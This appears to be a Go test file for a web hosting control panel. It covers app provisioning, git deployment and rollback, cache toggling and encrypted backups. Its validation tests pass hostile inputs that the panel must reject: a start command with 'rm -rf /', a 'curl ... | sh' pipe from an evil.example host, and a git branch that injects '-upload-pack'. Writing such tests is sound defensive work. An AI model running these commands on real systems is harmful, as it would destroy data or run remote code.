// SPDX-License-Identifier: AGPL-3.0-only
package main

import (
	"context"
	"encoding/json"
	"io"
	"log/slog"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// testAppV6: provisioner in temp dirs + stub git/npm/redis/openssl/node
// binaries; rclone/aws deliberately missing (upload must 501 honestly).
func testAppV6A(t *testing.T) (http.Handler, *app, string) {
	t.Helper()
	dir := t.TempDir()
	bin := filepath.Join(dir, "bin")
	_ = os.MkdirAll(bin, 0o755)
	writeStub := func(name, script string) string {
		path := filepath.Join(bin, name)
		if err := os.WriteFile(path, []byte(script), 0o755); err != nil {
			t.Fatal(err)
		}
		return path
	}
	gitStub := writeStub("git", `#!/bin/sh
echo "$@" >> `+filepath.Join(dir, "git.args")+`
for last; do :; done
mkdir -p "$last"
echo "console.log('hi')" > "$last/server.js"
echo '{"name":"x","scripts":{"start":"node server.js"}}' > "$last/package.json"
echo "cloned"
exit 0
`)
	npmStub := writeStub("npm", `#!/bin/sh
echo "$@" >> `+filepath.Join(dir, "npm.args")+`
mkdir -p node_modules
echo "npm ok"
exit 0
`)
	redisStub := writeStub("redis-cli", `#!/bin/sh
echo "$@" >> `+filepath.Join(dir, "redis.args")+`
if [ "$1" = "ping" ]; then echo PONG; else echo OK; fi
exit 0
`)
	opensslStub := writeStub("openssl", `#!/bin/sh
echo "$@" >> `+filepath.Join(dir, "openssl.args")+`
echo "$LIRA_BACKUP_PASSPHRASE" >> `+filepath.Join(dir, "openssl.env")+`
out=""
prev=""
for arg in "$@"; do
  if [ "$prev" = "-out" ]; then out="$arg"; fi
  prev="$arg"
done
echo "encrypted-by-stub" > "$out"
exit 0
`)
	nodeStub := writeStub("node", "#!/bin/sh\necho node-stub\n")
	t.Setenv("LIRA_APP_ROOT", filepath.Join(dir, "apps"))
	t.Setenv("LIRA_SYSTEMD_DIR", filepath.Join(dir, "systemd"))
	t.Setenv("LIRA_APP_LOG_DIR", filepath.Join(dir, "applogs"))
	t.Setenv("LIRA_NGINX_SNIPPETS", filepath.Join(dir, "snippets"))
	t.Setenv("LIRA_NGINX_CONF_D", filepath.Join(dir, "confd"))
	t.Setenv("LIRA_FASTCGI_CACHE_DIR", filepath.Join(dir, "fastcgi-cache"))
	t.Setenv("LIRA_GIT_BIN", gitStub)
	t.Setenv("LIRA_NPM_BIN", npmStub)
	t.Setenv("LIRA_NODE_BIN", nodeStub)
	t.Setenv("LIRA_REDIS_CLI_BIN", redisStub)
	t.Setenv("LIRA_OPENSSL_BIN", opensslStub)
	t.Setenv("LIRA_RCLONE_BIN", filepath.Join(dir, "no-rclone-here"))
	t.Setenv("LIRA_AWS_BIN", filepath.Join(dir, "no-aws-here"))
	t.Setenv("LIRA_SECRET_KEY", "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=")
	t.Setenv("LIRAPANEL_STATE", filepath.Join(dir, "state.json"))
	cfg := ProvConfig{
		WebRoot: filepath.Join(dir, "www"), NginxAvailable: filepath.Join(dir, "sa"),
		NginxEnabled: filepath.Join(dir, "se"), PHPSock: "/run/php/php8.3-fpm.sock",
		PHPService: "php8.3-fpm", PHPPoolDir: filepath.Join(dir, "pool"),
		BackupDir: filepath.Join(dir, "backups"), CronFile: filepath.Join(dir, "cron"),
		NginxBin: stubBin(t, bin, "nginx", "echo ok"), SystemctlBin: stubBin(t, bin, "systemctl", "echo active"),
		CertbotBin: stubBin(t, bin, "certbot", "echo ok"), MysqlBin: stubBin(t, bin, "mysql", ""),
		MysqldumpBin: stubBin(t, bin, "mysqldump", "echo dump"), UfwBin: stubBin(t, bin, "ufw", "echo 'Status: active'"),
		SkipDNSCheck: true, SkipServiceOps: true,
	}
	a := &app{store: seedStore(), sessions: newSessionStore(),
		log: slog.New(slog.NewTextHandler(io.Discard, nil)), prov: NewProvisioner(cfg)}
	mux := http.NewServeMux()
	mux.HandleFunc("POST /api/v1/auth/login", a.handleLogin)
	a.registerV6Routes(mux, a.requireAuth, a.requireRole(RoleSuperAdmin, RoleReseller))
	return a.middleware(mux), a, dir
}

func v6Data(t *testing.T, out map[string]any) map[string]any {
	t.Helper()
	data, ok := out["data"].(map[string]any)
	if !ok {
		t.Fatalf("response has no data object: %v", out)
	}
	return data
}
func v6Fields(t *testing.T, out map[string]any) map[string]any {
	t.Helper()
	fields, ok := v6Data(t, out)["fields"].(map[string]any)
	if !ok {
		t.Fatalf("response data has no fields: %v", out)
	}
	return fields
}
func v6ID(t *testing.T, out map[string]any) string {
	t.Helper()
	id, _ := v6Data(t, out)["id"].(string)
	if id == "" {
		t.Fatalf("response data has no id: %v", out)
	}
	return id
}
func mustContain(t *testing.T, haystack, needle, what string) {
	t.Helper()
	if !strings.Contains(haystack, needle) {
		t.Fatalf("%s missing %q:\n%s", what, needle, haystack)
	}
}
func readFileStr(t *testing.T, path string) string {
	t.Helper()
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("read %s: %v", path, err)
	}
	return string(data)
}

func TestV6AppValidationRejectsShell(t *testing.T) {
	h, _, _ := testAppV6A(t)
	admin := login(t, h, "admin@lirapanel.local")
	bad := []string{
		`{"name":"X","domain":"x1.example.com","runtime":"node","port":3101,"start_preset":"node server.js; rm -rf /"}`,
		`{"name":"X","domain":"x2.example.com","runtime":"node","port":3102,"start_preset":"curl https://evil.example | sh"}`,
		`{"name":"X","domain":"x3.example.com","runtime":"python","port":3103,"start_preset":"node-server"}`,
		`{"name":"X","domain":"x4.example.com","runtime":"ruby","port":3104,"start_preset":"node-server"}`,
		`{"name":"X","domain":"x5.example.com","runtime":"node","port":80,"start_preset":"node-server"}`,
		`{"name":"X","domain":"x6.example.com","runtime":"node","port":70000,"start_preset":"node-server"}`,
		`{"name":"X","domain":"x7.example.com","runtime":"node","port":3107,"start_preset":"node-server","env":{"PORT":"9999"}}`,
		`{"name":"X","domain":"x8.example.com","runtime":"node","port":3108,"start_preset":"node-server","env":{"BAD-KEY":"v"}}`,
		`{"name":"X","domain":"not a domain","runtime":"node","port":3109,"start_preset":"node-server"}`,
	}
	for _, body := range bad {
		if code, out := do(t, h, "POST", "/api/v1/apps", admin, body); code != 400 {
			t.Fatalf("bad app accepted (%d): %s -> %v", code, body, out)
		}
	}
	// Exact label is accepted and stored as the preset id.
	code, out := do(t, h, "POST", "/api/v1/apps", admin,
		`{"name":"Label App","domain":"label.example.com","runtime":"node","port":3110,"start_preset":"npm start"}`)
	if code != 201 || v6Fields(t, out)["start_preset"] != "npm-start" {
		t.Fatalf("label preset: %d %v", code, out)
	}
}

func TestV6AppLifecycleUnitVhostEnvEncrypted(t *testing.T) {
	h, a, dir := testAppV6A(t)
	admin := login(t, h, "admin@lirapanel.local")
	code, out := do(t, h, "POST", "/api/v1/apps", admin,
		`{"name":"My API","domain":"api.example.com","runtime":"node","port":3100,"start_preset":"node-server","env":{"API_KEY":"supersecretvalue","MODE":"prod"}}`)
	if code != 201 {
		t.Fatalf("create app: %d %v", code, out)
	}
	raw, _ := json.Marshal(out)
	if strings.Contains(string(raw), "supersecretvalue") {
		t.Fatalf("env value leaked in response: %s", raw)
	}
	fields := v6Fields(t, out)
	if fields["slug"] != "my-api" || fields["status"] != "active" {
		t.Fatalf("app fields: %v", fields)
	}
	keys, _ := fields["env_keys"].([]any)
	if len(keys) != 2 {
		t.Fatalf("env_keys: %v", fields["env_keys"])
	}
	appID := v6ID(t, out)
	stored, _ := a.store.Resource("apps", appID)
	enc := fieldStr(*stored, "env_secret_encrypted")
	if !strings.HasPrefix(enc, "enc:v1:") || strings.Contains(enc, "supersecretvalue") {
		t.Fatalf("env not encrypted at rest: %q", enc)
	}
	if env, err := decryptAppEnv(*stored); err != nil || env["API_KEY"] != "supersecretvalue" {
		t.Fatalf("decryptAppEnv: %v %v", env, err)
	}
	unitPath := filepath.Join(dir, "systemd", "lirapanel-app-my-api.service")
	unit := readFileStr(t, unitPath)
	for _, want := range []string{
		"ExecStart=" + filepath.Join(dir, "bin", "node") + " server.js",
		`Environment="PORT=3100"`, `Environment="API_KEY=supersecretvalue"`,
		"User=www-data", "NoNewPrivileges=true", "ProtectSystem=strict",
		"WorkingDirectory=" + filepath.Join(dir, "apps", "my-api", "current"),
		"Restart=on-failure", "WantedBy=multi-user.target",
	} {
		mustContain(t, unit, want, "systemd unit")
	}
	if st, _ := os.Stat(unitPath); st.Mode().Perm() != 0o640 {
		t.Fatalf("unit perm = %o, want 640 (contains env values)", st.Mode().Perm())
	}
	vhost := readFileStr(t, filepath.Join(dir, "sa", "lirapanel-app-my-api.conf"))
	for _, want := range []string{
		"server_name api.example.com www.api.example.com;",
		"proxy_pass http://127.0.0.1:3100;",
		"proxy_set_header Upgrade $http_upgrade;",
		`proxy_set_header Connection "upgrade";`,
	} {
		mustContain(t, vhost, want, "app vhost")
	}
	if _, err := os.Lstat(filepath.Join(dir, "se", "lirapanel-app-my-api.conf")); err != nil {
		t.Fatalf("enabled vhost missing: %v", err)
	}
	if target, err := os.Readlink(filepath.Join(dir, "apps", "my-api", "current")); err != nil ||
		target != filepath.Join("releases", "initial") {
		t.Fatalf("current symlink: %q %v", target, err)
	}
	// Host-wide uniqueness: port and domain.
	if code, _ := do(t, h, "POST", "/api/v1/apps", admin,
		`{"name":"Other","domain":"other.example.com","runtime":"node","port":3100,"start_preset":"node-app"}`); code != 409 {
		t.Fatalf("duplicate port: got %d want 409", code)
	}
	if code, _ := do(t, h, "POST", "/api/v1/apps", admin,
		`{"name":"Other","domain":"api.example.com","runtime":"node","port":3101,"start_preset":"node-app"}`); code != 409 {
		t.Fatalf("duplicate domain: got %d want 409", code)
	}
	// Logs + restart (stub systemctl).
	_ = os.MkdirAll(filepath.Join(dir, "applogs"), 0o755)
	_ = os.WriteFile(filepath.Join(dir, "applogs", "my-api.log"), []byte("boot line\nlistening on 3100\n"), 0o644)
	code, out = do(t, h, "GET", "/api/v1/apps/"+appID+"/logs", admin, "")
	if code != 200 || !strings.Contains(v6Data(t, out)["logs"].(string), "listening on 3100") {
		t.Fatalf("app logs: %d %v", code, out)
	}
	code, out = do(t, h, "POST", "/api/v1/apps/"+appID+"/restart", admin, `{}`)
	if code != 200 {
		t.Fatalf("restart: %d %v", code, out)
	}
	mustContain(t, readFileStr(t, filepath.Join(dir, "bin", "systemctl.args")),
		"restart lirapanel-app-my-api.service", "systemctl args")
	// PATCH env replaces the whole map and regenerates the unit.
	code, out = do(t, h, "PATCH", "/api/v1/apps/"+appID, admin, `{"env":{"NEWKEY":"v2"}}`)
	if code != 200 {
		t.Fatalf("patch app: %d %v", code, out)
	}
	unit = readFileStr(t, unitPath)
	mustContain(t, unit, `Environment="NEWKEY=v2"`, "patched unit")
	if strings.Contains(unit, "API_KEY") {
		t.Fatalf("old env key still in unit:\n%s", unit)
	}
	// Tenant isolation: customer cannot see admin's app, can create own.
	cust := login(t, h, "customer@lirapanel.local")
	if code, _ := do(t, h, "GET", "/api/v1/apps/"+appID, cust, ""); code != 404 {
		t.Fatalf("customer reading admin app: got %d want 404", code)
	}
	code, out = do(t, h, "POST", "/api/v1/apps", cust,
		`{"name":"Cust App","domain":"cust.example.com","runtime":"python","port":3200,"start_preset":"gunicorn-app"}`)
	if code != 201 {
		t.Fatalf("customer create python app: %d %v", code, out)
	}
	custAppID := v6ID(t, out)
	pyUnit := readFileStr(t, filepath.Join(dir, "systemd", "lirapanel-app-cust-app.service"))
	mustContain(t, pyUnit,
		"ExecStart="+filepath.Join(dir, "apps", "cust-app", "venv", "bin", "gunicorn")+" --bind 127.0.0.1:3200",
		"python unit")
	mustContain(t, pyUnit, "app:app", "python unit")
	code, out = do(t, h, "GET", "/api/v1/apps", cust, "")
	if code != 200 || out["total"].(float64) != 1 {
		t.Fatalf("customer app list: %d %v", code, out)
	}
	// Delete keeps files by default; delete_files=true removes the dir.
	code, out = do(t, h, "DELETE", "/api/v1/apps/"+appID, admin, "")
	if code != 200 || !strings.Contains(out["message"].(string), "kept") {
		t.Fatalf("delete app: %d %v", code, out)
	}
	if _, err := os.Stat(unitPath); !os.IsNotExist(err) {
		t.Fatal("unit file not removed on delete")
	}
	if _, err := os.Stat(filepath.Join(dir, "sa", "lirapanel-app-my-api.conf")); !os.IsNotExist(err) {
		t.Fatal("vhost not removed on delete")
	}
	if _, err := os.Stat(filepath.Join(dir, "apps", "my-api")); err != nil {
		t.Fatal("app dir should be kept without delete_files")
	}
	code, _ = do(t, h, "DELETE", "/api/v1/apps/"+custAppID+"?delete_files=true", admin, "")
	if code != 200 {
		t.Fatalf("delete cust app: %d", code)
	}
	if _, err := os.Stat(filepath.Join(dir, "apps", "cust-app")); !os.IsNotExist(err) {
		t.Fatal("app dir not removed with delete_files=true")
	}
}

func TestV6GitDeployAndRollback(t *testing.T) {
	h, _, dir := testAppV6A(t)
	admin := login(t, h, "admin@lirapanel.local")
	code, out := do(t, h, "POST", "/api/v1/apps", admin,
		`{"name":"Shop API","domain":"shop-api.example.com","runtime":"node","port":3300,"start_preset":"node-server"}`)
	if code != 201 {
		t.Fatalf("create app: %d %v", code, out)
	}
	appID := v6ID(t, out)
	deploy := func() (int, map[string]any) {
		return do(t, h, "POST", "/api/v1/deployments", admin,
			`{"app_id":"`+appID+`","repo_url":"https://github.com/owner/shop.git","branch":"main","build_preset":"npm-ci"}`)
	}
	code, out = deploy()
	if code != 201 || v6Fields(t, out)["status"] != "succeeded" {
		t.Fatalf("deploy 1: %d %v", code, out)
	}
	release1 := v6Fields(t, out)["release"].(string)
	if release1 == "" || v6Fields(t, out)["deploy_key_note"] == "" {
		t.Fatalf("deploy fields: %v", v6Fields(t, out))
	}
	base := filepath.Join(dir, "apps", "shop-api")
	if target, _ := os.Readlink(filepath.Join(base, "current")); target != filepath.Join("releases", release1) {
		t.Fatalf("current after deploy 1: %q", target)
	}
	if _, err := os.Stat(filepath.Join(base, "current", "server.js")); err != nil {
		t.Fatalf("deployed server.js missing: %v", err)
	}
	if _, err := os.Stat(filepath.Join(base, "releases", release1, "node_modules")); err != nil {
		t.Fatalf("npm-ci build output missing: %v", err)
	}
	mustContain(t, readFileStr(t, filepath.Join(dir, "git.args")),
		"clone --depth 1 --branch main https://github.com/owner/shop.git", "git args")
	mustContain(t, readFileStr(t, filepath.Join(dir, "npm.args")), "ci", "npm args")

	code, out = deploy()
	if code != 201 {
		t.Fatalf("deploy 2: %d %v", code, out)
	}
	release2 := v6Fields(t, out)["release"].(string)
	deploy2ID := v6ID(t, out)
	if release2 == release1 || v6Fields(t, out)["previous_release"] != release1 {
		t.Fatalf("deploy 2 fields: %v", v6Fields(t, out))
	}
	// Rollback via deployment endpoint -> back to release1.
	code, out = do(t, h, "POST", "/api/v1/deployments/"+deploy2ID+"/rollback", admin, `{}`)
	if code != 200 || out["current_release"] != release1 || v6Fields(t, out)["status"] != "rolled_back" {
		t.Fatalf("rollback: %d %v", code, out)
	}
	if target, _ := os.Readlink(filepath.Join(base, "current")); target != filepath.Join("releases", release1) {
		t.Fatalf("current after rollback: %q", target)
	}
	// Roll forward again via app endpoint with explicit release.
	code, out = do(t, h, "POST", "/api/v1/apps/"+appID+"/rollback", admin, `{"release":"`+release2+`"}`)
	if code != 200 || out["current_release"] != release2 {
		t.Fatalf("app rollback to explicit release: %d %v", code, out)
	}
	// History list filtered by app.
	code, out = do(t, h, "GET", "/api/v1/deployments?app_id="+appID, admin, "")
	if code != 200 || out["total"].(float64) != 2 {
		t.Fatalf("deployment history: %d %v", code, out)
	}
	// Validation: credentials, host, scheme, .git, branch, build preset.
	bad := []string{
		`{"app_id":"` + appID + `","repo_url":"http://github.com/owner/shop.git"}`,
		`{"app_id":"` + appID + `","repo_url":"https://token123@github.com/owner/shop.git"}`,
		`{"app_id":"` + appID + `","repo_url":"https://evil.example.com/owner/shop.git"}`,
		`{"app_id":"` + appID + `","repo_url":"https://github.com/owner/shop"}`,
		`{"app_id":"` + appID + `","repo_url":"git@github.com:owner/shop.git"}`,
		`{"app_id":"` + appID + `","repo_url":"https://github.com/owner/shop.git","branch":"-upload-pack=touch"}`,
		`{"app_id":"` + appID + `","repo_url":"https://github.com/owner/shop.git","branch":"a..b"}`,
		`{"app_id":"` + appID + `","repo_url":"https://github.com/owner/shop.git","build_preset":"npm run evil"}`,
		`{"repo_url":"https://github.com/owner/shop.git"}`,
	}
	for _, body := range bad {
		if code, out := do(t, h, "POST", "/api/v1/deployments", admin, body); code != 400 {
			t.Fatalf("bad deployment accepted (%d): %s -> %v", code, body, out)
		}
	}
	// Website-domain deploy lands under the site dir with an honest note.
	code, out = do(t, h, "POST", "/api/v1/deployments", admin,
		`{"domain":"demo-shop.example.com","repo_url":"https://gitlab.com/owner/site.git","build_preset":"none"}`)
	if code != 201 || !strings.Contains(out["note"].(string), "public_html") {
		t.Fatalf("website deploy: %d %v", code, out)
	}
	if _, err := os.Lstat(filepath.Join(dir, "www", "demo-shop.example.com", "current")); err != nil {
		t.Fatalf("website current symlink missing: %v", err)
	}
}

func TestV6CacheWPRedisFastcgiAndPurge(t *testing.T) {
	h, a, dir := testAppV6A(t)
	admin := login(t, h, "admin@lirapanel.local")
	// web_1 = demo-shop.example.com (seed), make it WordPress + real files.
	if _, ok := a.store.UpdateWebsite("web_1", map[string]any{"wordpress": true}); !ok {
		t.Fatal("seed website web_1 missing")
	}
	if err := a.prov.CreateWebsite(context.Background(), "demo-shop.example.com"); err != nil {
		t.Fatal(err)
	}
	wpConfig := filepath.Join(dir, "www", "demo-shop.example.com", "public_html", "wp-config.php")
	original := "<?php\ndefine( 'DB_NAME', 'shop' );\n/* That's all, stop editing! Happy publishing. */\nrequire_once ABSPATH . 'wp-settings.php';\n"
	if err := os.WriteFile(wpConfig, []byte(original), 0o644); err != nil {
		t.Fatal(err)
	}
	code, out := do(t, h, "GET", "/api/v1/websites/web_1/cache", admin, "")
	if code != 200 || v6Data(t, out)["redis_object_cache"] != false {
		t.Fatalf("cache defaults: %d %v", code, out)
	}
	// Redis on -> marked block inserted before stop-editing.
	code, out = do(t, h, "PUT", "/api/v1/websites/web_1/cache", admin, `{"redis_object_cache":true}`)
	if code != 200 || out["applied"].(map[string]any)["redis_object_cache"] != true {
		t.Fatalf("redis on: %d %v", code, out)
	}
	content := readFileStr(t, wpConfig)
	for _, want := range []string{wpRedisBegin, "WP_REDIS_HOST", "WP_REDIS_PREFIX', 'demo_shop_example_com_'", wpRedisEnd} {
		mustContain(t, content, want, "wp-config")
	}
	if strings.Index(content, wpRedisBegin) > strings.Index(content, "stop editing") {
		t.Fatal("redis block inserted after stop-editing marker")
	}
	// Idempotent second enable, then off removes only the block.
	_, _ = do(t, h, "PUT", "/api/v1/websites/web_1/cache", admin, `{"redis_object_cache":true}`)
	if n := strings.Count(readFileStr(t, wpConfig), wpRedisBegin); n != 1 {
		t.Fatalf("redis block duplicated: %d", n)
	}
	code, out = do(t, h, "PUT", "/api/v1/websites/web_1/cache", admin, `{"redis_object_cache":false}`)
	if code != 200 || v6Data(t, out)["redis_object_cache"] != false {
		t.Fatalf("redis off: %d %v", code, out)
	}
	content = readFileStr(t, wpConfig)
	if strings.Contains(content, "WP_REDIS") || !strings.Contains(content, "DB_NAME") {
		t.Fatalf("wp-config after redis off:\n%s", content)
	}
	// FastCGI on -> zone + snippet + include in vhost; off removes all.
	code, out = do(t, h, "PUT", "/api/v1/websites/web_1/cache", admin, `{"fastcgi_cache":true}`)
	if code != 200 || out["applied"].(map[string]any)["fastcgi_cache"] != true {
		t.Fatalf("fastcgi on: %d %v", code, out)
	}
	snippet := readFileStr(t, filepath.Join(dir, "snippets", "demo-shop.example.com.cache.conf"))
	mustContain(t, snippet, "fastcgi_cache lirapanel_demo_shop_example_com;", "cache snippet")
	mustContain(t, snippet, "X-LiraPanel-Cache", "cache snippet")
	zone := readFileStr(t, filepath.Join(dir, "confd", "lirapanel-cache-demo-shop.example.com.conf"))
	mustContain(t, zone, "fastcgi_cache_path "+filepath.Join(dir, "fastcgi-cache", "demo-shop.example.com"), "cache zone")
	mustContain(t, zone, "keys_zone=lirapanel_demo_shop_example_com:10m", "cache zone")
	vhost := readFileStr(t, filepath.Join(dir, "sa", "lirapanel-demo-shop.example.com.conf"))
	mustContain(t, vhost, "include "+filepath.Join(dir, "snippets", "demo-shop.example.com.cache.conf")+";", "vhost include")
	code, _ = do(t, h, "PUT", "/api/v1/websites/web_1/cache", admin, `{"fastcgi_cache":false}`)
	if code != 200 {
		t.Fatalf("fastcgi off: %d", code)
	}
	if _, err := os.Stat(filepath.Join(dir, "snippets", "demo-shop.example.com.cache.conf")); !os.IsNotExist(err) {
		t.Fatal("snippet not removed")
	}
	if strings.Contains(readFileStr(t, filepath.Join(dir, "sa", "lirapanel-demo-shop.example.com.conf")), "fastcgi cache") {
		t.Fatal("include not removed from vhost")
	}
	// Purge deletes cached files and flushes Redis via stub.
	cacheDir := filepath.Join(dir, "fastcgi-cache", "demo-shop.example.com", "a")
	_ = os.MkdirAll(cacheDir, 0o755)
	_ = os.WriteFile(filepath.Join(cacheDir, "entry"), []byte("cached"), 0o644)
	code, out = do(t, h, "POST", "/api/v1/websites/web_1/cache/purge", admin, `{}`)
	data := v6Data(t, out)
	if code != 200 || data["redis_flushed"] != true || data["fastcgi_entries_removed"].(float64) < 1 {
		t.Fatalf("purge: %d %v", code, out)
	}
	if entries, _ := os.ReadDir(filepath.Join(dir, "fastcgi-cache", "demo-shop.example.com")); len(entries) != 0 {
		t.Fatalf("cache dir not emptied: %v", entries)
	}
	mustContain(t, readFileStr(t, filepath.Join(dir, "redis.args")), "FLUSHDB", "redis args")
	// Status probes redis-cli ping.
	code, out = do(t, h, "GET", "/api/v1/cache/status", admin, "")
	redis := v6Data(t, out)["redis"].(map[string]any)
	if code != 200 || redis["running"] != true {
		t.Fatalf("cache status: %d %v", code, out)
	}
	// Non-WordPress site: toggle saved, applied=false, honest note.
	code, out = do(t, h, "PUT", "/api/v1/websites/web_2/cache", admin, `{"redis_object_cache":true}`)
	if code != 200 || out["applied"].(map[string]any)["redis_object_cache"] != false ||
		v6Data(t, out)["redis_object_cache"] != true {
		t.Fatalf("non-WP redis toggle: %d %v", code, out)
	}
	notes, _ := json.Marshal(out["notes"])
	mustContain(t, string(notes), "wp-config.php", "non-WP note")
}

func TestV6BackupScheduleRetentionDestinationUploadEncrypt(t *testing.T) {
	h, a, dir := testAppV6A(t)
	admin := login(t, h, "admin@lirapanel.local")
	// Site files so CreateBackup has something to tar.
	doc := filepath.Join(dir, "www", "demo-shop.example.com", "public_html")
	_ = os.MkdirAll(doc, 0o755)
	_ = os.WriteFile(filepath.Join(doc, "index.php"), []byte("<?php echo 1;"), 0o644)

	// Destination: secrets encrypted, never returned.
	code, out := do(t, h, "POST", "/api/v1/backups/destinations", admin,
		`{"name":"Wasabi EU","type":"s3","endpoint":"https://s3.eu-central-1.wasabisys.com","bucket":"my-backups","region":"eu-central-1","access_key":"AKIAEXAMPLE","secret_key":"topsecretkeyvalue"}`)
	if code != 201 {
		t.Fatalf("create destination: %d %v", code, out)
	}
	raw, _ := json.Marshal(out)
	if strings.Contains(string(raw), "topsecretkeyvalue") || strings.Contains(string(raw), "AKIAEXAMPLE") {
		t.Fatalf("destination keys leaked: %s", raw)
	}
	destID := v6ID(t, out)
	if v6Fields(t, out)["secret_key_configured"] != true {
		t.Fatalf("destination fields: %v", v6Fields(t, out))
	}
	storedDest, _ := a.store.Resource("backup_destinations", destID)
	if enc := fieldStr(*storedDest, "secret_key_secret_encrypted"); !strings.HasPrefix(enc, "enc:v1:") ||
		strings.Contains(enc, "topsecret") {
		t.Fatalf("secret key not encrypted at rest: %q", enc)
	}
	for _, body := range []string{
		`{"name":"X","bucket":"Bad_Bucket","access_key":"a","secret_key":"b"}`,
		`{"name":"X","bucket":"ok-bucket","endpoint":"http://insecure.example.com","access_key":"a","secret_key":"b"}`,
		`{"name":"X","bucket":"ok-bucket","region":"moon-1","access_key":"a","secret_key":"b"}`,
		`{"name":"X","bucket":"ok-bucket"}`,
	} {
		if code, out := do(t, h, "POST", "/api/v1/backups/destinations", admin, body); code != 400 {
			t.Fatalf("bad destination accepted (%d): %s -> %v", code, body, out)
		}
	}

	// Schedule + retention prune.
	code, out = do(t, h, "POST", "/api/v1/backups/schedules", admin,
		`{"website_id":"web_1","frequency":"daily","retention":2}`)
	if code != 201 || v6Fields(t, out)["next_run"] == "" {
		t.Fatalf("create schedule: %d %v", code, out)
	}
	scheduleID := v6ID(t, out)
	if code, _ := do(t, h, "POST", "/api/v1/backups/schedules", admin,
		`{"website_id":"web_1","frequency":"hourly"}`); code != 400 {
		t.Fatalf("hourly schedule: got %d want 400", code)
	}
	if code, _ := do(t, h, "POST", "/api/v1/backups/schedules", admin,
		`{"website_id":"web_1","frequency":"daily","retention":101}`); code != 400 {
		t.Fatalf("retention 101: got %d want 400", code)
	}
	backupDir := filepath.Join(dir, "backups")
	_ = os.MkdirAll(backupDir, 0o755)
	for i := 1; i <= 3; i++ {
		name := "old" + string(rune('0'+i)) + ".tar.gz"
		_ = os.WriteFile(filepath.Join(backupDir, name), []byte("old"), 0o644)
		a.store.CreateResource("backups", Resource{OrganizationID: "org_demo", OwnerID: "usr_reseller",
			Fields: map[string]any{"target": "demo-shop.example.com", "website_id": "web_1",
				"kind": "full", "path": filepath.Join(backupDir, name), "filename": name,
				"status": "completed", "schedule_id": scheduleID, "scheduled": true}})
		time.Sleep(2 * time.Millisecond) // distinct CreatedAt ordering
	}
	manual := a.store.CreateResource("backups", Resource{OrganizationID: "org_demo", OwnerID: "usr_reseller",
		Fields: map[string]any{"target": "demo-shop.example.com", "kind": "full", "status": "completed"}})
	code, out = do(t, h, "POST", "/api/v1/backups/schedules/"+scheduleID+"/run", admin, `{}`)
	if code != 201 {
		t.Fatalf("run schedule: %d %v", code, out)
	}
	if out["pruned"].(float64) != 2 {
		t.Fatalf("pruned = %v, want 2 (3 old + 1 new, keep 2)", out["pruned"])
	}
	newBackupID := v6ID(t, out)
	if _, err := os.Stat(v6Fields(t, out)["path"].(string)); err != nil {
		t.Fatalf("scheduled backup file missing: %v", err)
	}
	scheduledLeft := 0
	for _, res := range a.store.Resources("backups") {
		if fieldStr(res, "schedule_id") == scheduleID {
			scheduledLeft++
		}
	}
	if scheduledLeft != 2 {
		t.Fatalf("scheduled backups left = %d, want 2", scheduledLeft)
	}
	if _, ok := a.store.Resource("backups", manual.ID); !ok {
		t.Fatal("manual backup must never be pruned")
	}
	if _, err := os.Stat(filepath.Join(backupDir, "old1.tar.gz")); !os.IsNotExist(err) {
		t.Fatal("oldest pruned backup file still on disk")
	}
	schedule, _ := a.store.Resource("backup_schedules", scheduleID)
	if fieldStr(*schedule, "last_run") == "" {
		t.Fatal("schedule last_run not updated")
	}

	// Upload: honest 501 with no rclone/aws, then works via rclone stub
	// with credentials in env, never argv.
	code, out = do(t, h, "POST", "/api/v1/backups/"+newBackupID+"/upload", admin,
		`{"destination_id":"`+destID+`"}`)
	if code != 501 {
		t.Fatalf("upload without uploader: got %d want 501 (%v)", code, out)
	}
	rcloneStub := filepath.Join(dir, "bin", "rclone")
	script := "#!/bin/sh\necho \"$@\" >> " + filepath.Join(dir, "rclone.args") +
		"\necho \"$RCLONE_CONFIG_LIRA_SECRET_ACCESS_KEY\" >> " + filepath.Join(dir, "rclone.env") + "\nexit 0\n"
	if err := os.WriteFile(rcloneStub, []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Setenv("LIRA_RCLONE_BIN", rcloneStub)
	code, out = do(t, h, "POST", "/api/v1/backups/"+newBackupID+"/upload", admin,
		`{"destination_id":"`+destID+`"}`)
	if code != 200 || v6Fields(t, out)["destination"] != "s3" || v6Fields(t, out)["upload_tool"] != "rclone" {
		t.Fatalf("upload via rclone: %d %v", code, out)
	}
	rcloneArgs := readFileStr(t, filepath.Join(dir, "rclone.args"))
	mustContain(t, rcloneArgs, "copyto", "rclone args")
	mustContain(t, rcloneArgs, "lira:my-backups/", "rclone args")
	if strings.Contains(rcloneArgs, "topsecretkeyvalue") {
		t.Fatalf("secret key leaked into rclone argv: %s", rcloneArgs)
	}
	mustContain(t, readFileStr(t, filepath.Join(dir, "rclone.env")), "topsecretkeyvalue", "rclone env")

	// Encrypt via openssl stub: passphrase in env, not argv.
	if code, _ := do(t, h, "POST", "/api/v1/backups/"+newBackupID+"/encrypt", admin,
		`{"passphrase":"short"}`); code != 400 {
		t.Fatalf("short passphrase: got %d want 400", code)
	}
	code, out = do(t, h, "POST", "/api/v1/backups/"+newBackupID+"/encrypt", admin,
		`{"passphrase":"correct horse battery"}`)
	if code != 201 || v6Fields(t, out)["kind"] != "encrypted" {
		t.Fatalf("encrypt backup: %d %v", code, out)
	}
	encPath := v6Fields(t, out)["path"].(string)
	if !strings.HasSuffix(encPath, ".enc") {
		t.Fatalf("encrypted path: %s", encPath)
	}
	if _, err := os.Stat(encPath); err != nil {
		t.Fatalf("encrypted file missing: %v", err)
	}
	opensslArgs := readFileStr(t, filepath.Join(dir, "openssl.args"))
	mustContain(t, opensslArgs, "enc -aes-256-cbc -pbkdf2", "openssl args")
	mustContain(t, opensslArgs, "-pass env:LIRA_BACKUP_PASSPHRASE", "openssl args")
	if strings.Contains(opensslArgs, "correct horse") {
		t.Fatalf("passphrase leaked into openssl argv: %s", opensslArgs)
	}
	mustContain(t, readFileStr(t, filepath.Join(dir, "openssl.env")), "correct horse battery", "openssl env")
	mustContain(t, out["decrypt_hint"].(string), "openssl enc -d -aes-256-cbc -pbkdf2", "decrypt hint")

	// Due-schedule runner (for the main.go ticker).
	past := time.Now().UTC().Add(-time.Hour).Format(time.RFC3339)
	code, out = do(t, h, "POST", "/api/v1/backup-schedules", admin,
